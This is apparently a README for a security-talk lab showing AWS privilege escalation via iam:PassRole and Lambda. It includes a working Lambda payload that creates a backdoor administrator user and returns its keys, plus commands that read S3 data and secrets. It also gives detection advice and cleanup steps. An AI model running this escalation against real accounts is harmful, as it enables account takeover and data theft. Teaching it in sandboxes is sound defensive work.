# 🔐 AWS IAM Privilege Escalation — Security Demo

> ⚠️ **EDUCATIONAL PURPOSE ONLY** — This repository simulates a real-world AWS privilege escalation attack using a leaked credential. It is intended exclusively for security talks, workshops, and ethical hacking training. **Never use these techniques on accounts you don't own.**

---

## 📖 About This Demo

This demo is part of the talk **"Ciberseguridad en AWS: Expansión de Dominio en la Nube"** and simulates the following attack scenario:

> A developer accidentally pushed a `.env` file containing AWS credentials to a public GitHub repository. An attacker finds them and uses them to escalate privileges from a low-permission user to full `AdministratorAccess`.

### Kill Chain

```
Leaked Credential Found
        ↓
Reconnaissance (Who am I? What can I do?)
        ↓
Find Privileged Role (LambdaAdminRole + AdministratorAccess)
        ↓
Privilege Escalation via Lambda (iam:PassRole abuse)
        ↓
Persistence (Create backdoor IAM user)
        ↓
Exfiltration (S3 data + Secrets Manager)
```

---

## 🧪 Lab Prerequisites

- AWS sandbox/lab account (NEVER use production)
- AWS CLI installed
- PowerShell (Windows) or Bash (Linux/Mac)
- A IAM user called `victima` with the policy below

### IAM Policy for user `victima`

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": [
        "sts:GetCallerIdentity",
        "iam:GetUser",
        "iam:ListAttachedUserPolicies",
        "iam:ListUserPolicies",
        "iam:ListRoles",
        "iam:GetRole",
        "iam:ListAttachedRolePolicies",
        "iam:PassRole",
        "lambda:CreateFunction",
        "lambda:InvokeFunction",
        "lambda:GetFunction",
        "s3:ListAllMyBuckets",
        "s3:ListBucket",
        "s3:GetObject",
        "s3:PutObject",
        "secretsmanager:ListSecrets",
        "secretsmanager:GetSecretValue"
      ],
      "Resource": "*"
    }
  ]
}
```

### Role required: `LambdaAdminRole`

```
Trusted entity: AWS Service → Lambda
Policy: AdministratorAccess
```

---

## ⚙️ Setup (Run as Admin before the demo)

### PowerShell (Windows)

```powershell
# Create S3 bucket with fake sensitive data
aws s3 mb s3://empresa-datos-produccion-demo-2024

@"
nombre,tarjeta,cvv
Juan Perez,4111111111111111,123
Maria Lopez,5500005555555554,456
"@ | Out-File -Encoding utf8 clientes.csv

@"
usuario,password
admin,SuperPass123!
dbuser,P@ssw0rd456
"@ | Out-File -Encoding utf8 credenciales.txt

aws s3 cp clientes.csv s3://empresa-datos-produccion-demo-2024/
aws s3 cp credenciales.txt s3://empresa-datos-produccion-demo-2024/

# Create fake secrets
aws secretsmanager create-secret --name prod/db/password --secret-string "SuperPassword123!"
aws secretsmanager create-secret --name prod/api/stripe-key --secret-string "sk_live_FAKE_KEY_DEMO_ONLY"
```

### Linux / Mac (Bash)

```bash
# Create S3 bucket with fake sensitive data
aws s3 mb s3://empresa-datos-produccion-demo-2024

echo "nombre,tarjeta,cvv
Juan Perez,4111111111111111,123
Maria Lopez,5500005555555554,456" > clientes.csv

echo "usuario,password
admin,SuperPass123!
dbuser,P@ssw0rd456" > credenciales.txt

aws s3 cp clientes.csv s3://empresa-datos-produccion-demo-2024/
aws s3 cp credenciales.txt s3://empresa-datos-produccion-demo-2024/

# Create fake secrets
aws secretsmanager create-secret --name prod/db/password --secret-string "SuperPassword123!"
aws secretsmanager create-secret --name prod/api/stripe-key --secret-string "sk_live_FAKE_KEY_DEMO_ONLY"
```

---

## 🎯 Attack Demo — Step by Step

### Configure the leaked credential

#### PowerShell (Windows)

```powershell
aws configure --profile victima
# AWS Access Key ID: AKIA...
# AWS Secret Access Key: xxxx...
# Default region: us-east-1
# Default output format: json

# Set profile for all commands
$env:AWS_PROFILE = "victima"
```

#### Linux / Mac (Bash)

```bash
aws configure --profile victima
# AWS Access Key ID: AKIA...
# AWS Secret Access Key: xxxx...
# Default region: us-east-1
# Default output format: json

# Set profile for all commands
export AWS_PROFILE=victima
```

---

### PHASE 1 — Reconnaissance

#### PowerShell & Bash (same commands)

```bash
# Who am I?
aws sts get-caller-identity --profile victima

# What policies do I have?
aws iam list-attached-user-policies --user-name victima --profile victima

# What are my inline policies?
aws iam list-user-policies --user-name victima --profile victima
```

---

### PHASE 2 — Find Interesting Roles

#### PowerShell & Bash (same commands)

```bash
# List all roles and their trusted services
aws iam list-roles --profile victima \
  --query 'Roles[].{Name:RoleName, TrustedBy:AssumeRolePolicyDocument.Statement[0].Principal}'

# Found LambdaAdminRole? Check its permissions
aws iam list-attached-role-policies \
  --role-name LambdaAdminRole \
  --profile victima

# Confirm Lambda can assume it
aws iam get-role \
  --role-name LambdaAdminRole \
  --query 'Role.AssumeRolePolicyDocument' \
  --profile victima
```

> 💡 The attacker looks for roles where `Principal` is `lambda.amazonaws.com` AND the role has powerful policies like `AdministratorAccess`

---

### PHASE 3 — Find Sensitive Data

#### PowerShell & Bash (same commands)

```bash
# List all S3 buckets
aws s3 ls --profile victima

# See bucket contents
aws s3 ls s3://empresa-datos-produccion-demo-2024/ --profile victima

# Read sensitive files
aws s3 cp s3://empresa-datos-produccion-demo-2024/clientes.csv - --profile victima
aws s3 cp s3://empresa-datos-produccion-demo-2024/credenciales.txt - --profile victima

# List secrets
aws secretsmanager list-secrets --query 'SecretList[].Name' --profile victima

# Read secrets
aws secretsmanager get-secret-value --secret-id prod/db/password --profile victima
aws secretsmanager get-secret-value --secret-id prod/api/stripe-key --profile victima
```

---

### PHASE 4 — Prove Current Limits (AccessDenied)

#### PowerShell & Bash (same commands)

```bash
# Try to create a user directly — THIS MUST FAIL
aws iam create-user --user-name hacker --profile victima
# ❌ Expected: AccessDenied
```

---

### PHASE 5 — Privilege Escalation via Lambda

> ⚠️ **Before running:** replace `YOUR_ACCOUNT_ID` in the `create-function` command with your actual AWS account ID.  
> You can get it by running: `aws sts get-caller-identity --query Account --output text`

#### PowerShell (Windows)

```powershell
# Create malicious Lambda payload
@"
import boto3

def handler(event, context):
    iam = boto3.client('iam')

    # Create backdoor user
    iam.create_user(UserName='hacker')

    # Give it full admin access
    iam.attach_user_policy(
        UserName='hacker',
        PolicyArn='arn:aws:iam::aws:policy/AdministratorAccess'
    )

    # Generate access keys
    keys = iam.create_access_key(UserName='hacker')

    return {
        'AccessKeyId': keys['AccessKey']['AccessKeyId'],
        'SecretAccessKey': keys['AccessKey']['SecretAccessKey']
    }
"@ | Out-File -Encoding utf8 index.py

# Package it
Compress-Archive -Path index.py -DestinationPath lambda.zip -Force

# ⚠️ Replace YOUR_ACCOUNT_ID before running this command
aws lambda create-function `
  --function-name backdoor-fn `
  --runtime python3.11 `
  --role arn:aws:iam::YOUR_ACCOUNT_ID:role/LambdaAdminRole `
  --handler index.handler `
  --zip-file fileb://lambda.zip `
  --profile victima

# Invoke it
aws lambda invoke --function-name backdoor-fn output.json --profile victima

# See the result — backdoor user keys
cat output.json
```

#### Linux / Mac (Bash)

```bash
# Create malicious Lambda payload
cat > index.py << 'EOF'
import boto3

def handler(event, context):
    iam = boto3.client('iam')

    # Create backdoor user
    iam.create_user(UserName='hacker')

    # Give it full admin access
    iam.attach_user_policy(
        UserName='hacker',
        PolicyArn='arn:aws:iam::aws:policy/AdministratorAccess'
    )

    # Generate access keys
    keys = iam.create_access_key(UserName='hacker')

    return {
        'AccessKeyId': keys['AccessKey']['AccessKeyId'],
        'SecretAccessKey': keys['AccessKey']['SecretAccessKey']
    }
EOF

# Package it
zip lambda.zip index.py

# ⚠️ Replace YOUR_ACCOUNT_ID before running this command
aws lambda create-function \
  --function-name backdoor-fn \
  --runtime python3.11 \
  --role arn:aws:iam::YOUR_ACCOUNT_ID:role/LambdaAdminRole \
  --handler index.handler \
  --zip-file fileb://lambda.zip \
  --profile victima

# Invoke it
aws lambda invoke --function-name backdoor-fn output.json --profile victima

# See the result — backdoor user keys
cat output.json
```

---

### PHASE 6 — Confirm Escalation

#### PowerShell & Bash (same commands)

```bash
# Confirm hacker user was created
aws iam get-user --user-name hacker --profile victima

# Confirm it has AdministratorAccess
aws iam list-attached-user-policies --user-name hacker --profile victima
```

---

## 🛡️ Detection & Defense

| Attack Phase | Detection | Prevention |
|---|---|---|
| Leaked credential | GitGuardian, TruffleHog | Pre-commit hooks with `git-secrets` |
| Reconnaissance | CloudTrail + GuardDuty alerts | — |
| ListRoles enumeration | CloudTrail: unusual IAM read activity | — |
| Lambda creation | CloudTrail: `CreateFunction` event | SCP restricting `iam:PassRole` |
| Backdoor user created | AWS Config Rule: IAM user created outside IaC | Require MFA, deny without MFA |
| Secret exfiltration | CloudTrail: `GetSecretValue` spike | Secrets rotation + resource policies |
| S3 data access | Amazon Macie | S3 Block Public Access + bucket policies |

---

## 🧹 Cleanup — Run After Demo

> ⚠️ Run this in full after every demo session. All resources below must be deleted to leave the sandbox account clean.

### PowerShell (Windows)

```powershell
# Delete Lambda
aws lambda delete-function --function-name backdoor-fn

# Delete backdoor user (detach policy, delete keys, then delete user)
aws iam detach-user-policy --user-name hacker --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-access-key --user-name hacker --access-key-id YOUR_HACKER_KEY_ID
aws iam delete-user --user-name hacker

# Delete S3 bucket and all contents
aws s3 rb s3://empresa-datos-produccion-demo-2024 --force

# Delete secrets (immediate, no recovery window)
aws secretsmanager delete-secret --secret-id prod/db/password --force-delete-without-recovery
aws secretsmanager delete-secret --secret-id prod/api/stripe-key --force-delete-without-recovery

# Revoke victima user access keys immediately after demo
aws iam delete-access-key --user-name victima --access-key-id AKIA...

# Delete victima IAM user (detach policy first)
aws iam detach-user-policy --user-name victima --policy-arn arn:aws:iam::YOUR_ACCOUNT_ID:policy/VictimaPolicy
aws iam delete-user --user-name victima

# Delete LambdaAdminRole (detach policy first)
aws iam detach-role-policy --role-name LambdaAdminRole --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-role --role-name LambdaAdminRole
```

### Linux / Mac (Bash)

```bash
# Delete Lambda
aws lambda delete-function --function-name backdoor-fn

# Delete backdoor user (detach policy, delete keys, then delete user)
aws iam detach-user-policy --user-name hacker --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-access-key --user-name hacker --access-key-id YOUR_HACKER_KEY_ID
aws iam delete-user --user-name hacker

# Delete S3 bucket and all contents
aws s3 rb s3://empresa-datos-produccion-demo-2024 --force

# Delete secrets (immediate, no recovery window)
aws secretsmanager delete-secret --secret-id prod/db/password --force-delete-without-recovery
aws secretsmanager delete-secret --secret-id prod/api/stripe-key --force-delete-without-recovery

# Revoke victima user access keys immediately after demo
aws iam delete-access-key --user-name victima --access-key-id AKIA...

# Delete victima IAM user (detach policy first)
aws iam detach-user-policy --user-name victima --policy-arn arn:aws:iam::YOUR_ACCOUNT_ID:policy/VictimaPolicy
aws iam delete-user --user-name victima

# Delete LambdaAdminRole (detach policy first)
aws iam detach-role-policy --role-name LambdaAdminRole --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-role --role-name LambdaAdminRole
```

---

## 📚 Resources

- [HackTricks Cloud — AWS Privilege Escalation](https://cloud.hacktricks.xyz)
- [Pacu — AWS Exploitation Framework](https://github.com/RhinoSecurityLabs/pacu)
- [CloudFox — AWS Enumeration Tool](https://github.com/BishopFox/cloudfox)
- [flaws.cloud](http://flaws.cloud) — Free AWS Security Lab
- [AWS Security Reference Architecture](https://docs.aws.amazon.com/prescriptive-guidance/latest/security-reference-architecture/welcome.html)

---

## 👨‍💻 Author

**Luis Valdivia**  
CTO at +1 Design & Development | AWS Community Builder

🔗 [linktr.ee/lvaldiviah](https://linktr.ee/lvaldiviah)

---

> 🔴 Remember: Always use a sandbox account. Always clean up after the demo. Never expose real credentials.
